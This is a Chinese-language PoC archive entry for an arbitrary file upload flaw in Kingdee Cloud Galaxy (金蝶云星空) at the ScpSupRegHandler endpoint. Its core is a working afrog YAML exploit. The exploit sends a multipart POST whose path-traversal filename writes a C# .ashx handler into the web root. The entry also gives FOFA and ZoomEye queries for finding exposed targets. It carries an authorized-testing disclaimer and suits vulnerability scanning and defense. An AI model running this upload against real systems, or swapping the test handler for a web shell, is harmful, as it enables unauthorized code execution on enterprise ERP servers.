---
title: 'kindee-scpsupreghandler-fileupload: 金蝶云星空ScpSupRegHandler任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 金蝶
product: 金蝶云星空
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kindee-scpsupreghandler-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/49V2WmQ1uSpp5qSueb8Vg2YSo59km-R0bLfY4zQh7DLly-HEAE0wwqX_eCI8ojlba_IFiOQTnTUyp2LVUxEevYnfn-cix8gOcstvjHof6OtSkqcswMlH54s5GeL1RS-5NoG0Bz6eh2zrxzMv
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6OA%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202312/1978826_30003_0.htm
- https://stack.chaitin.com/poc/detail/4151
- https://github.com/yuziiiiiiiiii/Kingdee_k3cloud-ScpSupRegHandler-Upload-POC
- https://blog.csdn.net/weixin_43981050/article/details/134523305
- https://zone.ci/vulns/msec/307881.html
- https://www.secrss.com/articles/60830
- https://cn-sec.com/archives/2227555.html
- https://stack.chaitin.com/vuldb/detail/eff4c35e-ee6c-4ef3-aa17-0debe079b983
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2218705.html
- https://cn-sec.com/archives/2224990.html
- https://stack.chaitin.com/tool/detail/1255
---

# kindee-scpsupreghandler-fileupload: 金蝶云星空ScpSupRegHandler任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/49V2WmQ1uSpp5qSueb8Vg2YSo59km-R0bLfY4zQh7DLly-HEAE0wwqX_eCI8ojlba_IFiOQTnTUyp2LVUxEevYnfn-cix8gOcstvjHof6OtSkqcswMlH54s5GeL1RS-5NoG0Bz6eh2zrxzMv) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金蝶云星空
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

文件上传成功，访问路径：/K3Cloud/uploadfiles/{{randstr}}.ashxfofa: icon_hash="-1629133697" && title=="金蝶云星空"zoomeye: app:"金蝶云星空"

## PoC

```yaml
id: kindee-scpsupreghandler-fileupload

info:
  name: 金蝶云星空ScpSupRegHandler任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    文件上传成功，访问路径：/K3Cloud/uploadfiles/{{randstr}}.ashx
    fofa: icon_hash="-1629133697" && title=="金蝶云星空"
    zoomeye: app:"金蝶云星空"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIzOTM2MzczNQ==&mid=2247484053&idx=1&sn=c17c0187bbeeec104b3a0382b9f920aa
  tags: kindee,fileread
  created: 2023/12/12

set:
  rboundary: randomLowercase(8)
  randbody: randomLowercase(32)
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /k3cloud/SRM/ScpSupRegHandler
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"dbId_v\"\r\n\
        \r\n\
        .\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"FID\"\r\n\
        \r\n\
        2022\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"FAtt\"; filename=\"../../../../uploadfiles/{{randstr}}.ashx.\"\r\n\
        Content-Type: text/plain\r\n\
        \r\n\
        <%@ WebHandler Language=\"C#\" Class=\"TestHandler\" %>\r\n\
        using System;\r\n\
        using System.Web;\r\n\
        public class TestHandler : IHttpHandler {\r\n\
        public void\r\n\
        ProcessRequest (HttpContext context) {\r\n\
        context.Response.ContentType= \"text/plain\";\r\n\
        context.Response.Write(\"{{randbody}}\");\r\n\
        }\r\n\
        public bool IsReusable {\r\n\
        get {return false; }\r\n\
        }\r\n\
        }\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"IsSuccess": true')
  # r1:
  #   request:
  #     method: GET
  #     path: /K3Cloud/uploadfiles/{{randstr}}.ashx
  #   expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() #&& r1()
```

独立文件：[`pocs/2025/2025_kindee-scpsupreghandler-fileupload-金蝶云星空scpsupreghandler任意文件上传.yaml`](../../pocs/2025/2025_kindee-scpsupreghandler-fileupload-金蝶云星空scpsupreghandler任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kindee-scpsupreghandler-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6OA%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202312/1978826_30003_0.htm
- https://stack.chaitin.com/poc/detail/4151
- https://github.com/yuziiiiiiiiii/Kingdee_k3cloud-ScpSupRegHandler-Upload-POC
- https://blog.csdn.net/weixin_43981050/article/details/134523305
- https://zone.ci/vulns/msec/307881.html
- https://www.secrss.com/articles/60830
- https://cn-sec.com/archives/2227555.html
- https://stack.chaitin.com/vuldb/detail/eff4c35e-ee6c-4ef3-aa17-0debe079b983
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20%E4%BA%91%E6%98%9F%E7%A9%BA%20ScpSupRegHandler%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2218705.html
- https://cn-sec.com/archives/2224990.html
- https://stack.chaitin.com/tool/detail/1255
